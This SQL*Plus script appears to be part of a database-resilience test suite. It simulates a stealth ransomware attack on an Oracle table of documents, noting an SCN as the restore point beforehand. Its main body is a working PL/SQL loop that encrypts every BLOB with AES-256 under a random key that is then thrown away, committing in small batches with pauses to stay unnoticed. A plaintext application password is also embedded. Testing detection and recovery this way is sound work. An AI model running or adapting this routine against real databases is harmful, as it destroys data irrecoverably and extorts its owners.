-- ============================================================
-- T2_01_attaque_furtive.sql
-- Simulated stealth ransomware: AES-256 encryption of the BLOBs
-- in small batches with pauses (no real malware, test data only)
-- Run as SYSDBA: sqlplus / as sysdba (the script reconnects as app_compta)
-- ============================================================
SET LINESIZE 200 PAGESIZE 100
COL heure_debut FORMAT A20
COL info FORMAT A40

SPOOL logs\T2_01_attaque_furtive.log

-- 1. Reference point BEFORE the attack (needed for the restore in T5)
SELECT current_scn, TO_CHAR(SYSTIMESTAMP, 'YYYY-MM-DD HH24:MI:SS') AS heure_debut
FROM v$database;

-- 2. Attack parameters: documents per batch and pause between batches (seconds)
DEFINE taille_lot = 20
DEFINE pause_sec  = 1

-- 3. The attacker uses the compromised application account
CONNECT app_compta/"App#2026"@localhost:1521/orclpdb
SET SERVEROUTPUT ON
SHOW USER

DECLARE
  -- Random key, kept only in memory: it is lost at the end (like real ransomware)
  v_cle     RAW(32) := DBMS_CRYPTO.RANDOMBYTES(32);
  v_mode    PLS_INTEGER := DBMS_CRYPTO.ENCRYPT_AES256
                         + DBMS_CRYPTO.CHAIN_CBC
                         + DBMS_CRYPTO.PAD_PKCS5;
  v_clair   RAW(2000);
  v_chiffre RAW(2100);
  v_tmp     BLOB;
  v_n       PLS_INTEGER := 0;
  v_debut   TIMESTAMP   := SYSTIMESTAMP;
BEGIN
  FOR r IN (SELECT id_doc FROM shield_owner.documents ORDER BY id_doc) LOOP
    -- read the original content
    SELECT DBMS_LOB.SUBSTR(contenu, 2000, 1)
      INTO v_clair
      FROM shield_owner.documents
     WHERE id_doc = r.id_doc;

    -- encrypt it
    v_chiffre := DBMS_CRYPTO.ENCRYPT(v_clair, v_mode, v_cle);

    -- put the result in a temporary BLOB so a normal UPDATE can write it
    DBMS_LOB.CREATETEMPORARY(v_tmp, TRUE);
    DBMS_LOB.WRITEAPPEND(v_tmp, UTL_RAW.LENGTH(v_chiffre), v_chiffre);

    UPDATE shield_owner.documents
       SET contenu = v_tmp
     WHERE id_doc = r.id_doc;

    DBMS_LOB.FREETEMPORARY(v_tmp);
    v_n := v_n + 1;

    -- stealth: commit and pause after each small batch
    IF MOD(v_n, &taille_lot) = 0 THEN
      COMMIT;
      DBMS_SESSION.SLEEP(&pause_sec);
    END IF;
  END LOOP;
  COMMIT;

  DBMS_OUTPUT.PUT_LINE('Documents encrypted : ' || v_n);
  DBMS_OUTPUT.PUT_LINE('Duration (seconds)  : ' ||
    ROUND(EXTRACT(SECOND FROM (SYSTIMESTAMP - v_debut))
        + 60 * EXTRACT(MINUTE FROM (SYSTIMESTAMP - v_debut)), 1));
END;
/

-- 4. Verification: how many documents are still readable / now unreadable
SELECT 'LISIBLES' AS info, COUNT(*) AS n
FROM shield_owner.documents
WHERE DBMS_LOB.INSTR(contenu, UTL_RAW.CAST_TO_RAW('FACTURE'), 1, 1) = 1
UNION ALL
SELECT 'CHIFFRES', COUNT(*)
FROM shield_owner.documents
WHERE DBMS_LOB.INSTR(contenu, UTL_RAW.CAST_TO_RAW('FACTURE'), 1, 1) = 0;

SPOOL OFF

-- Go back to SYSDBA so the next script starts from the CDB root
CONNECT / AS SYSDBA
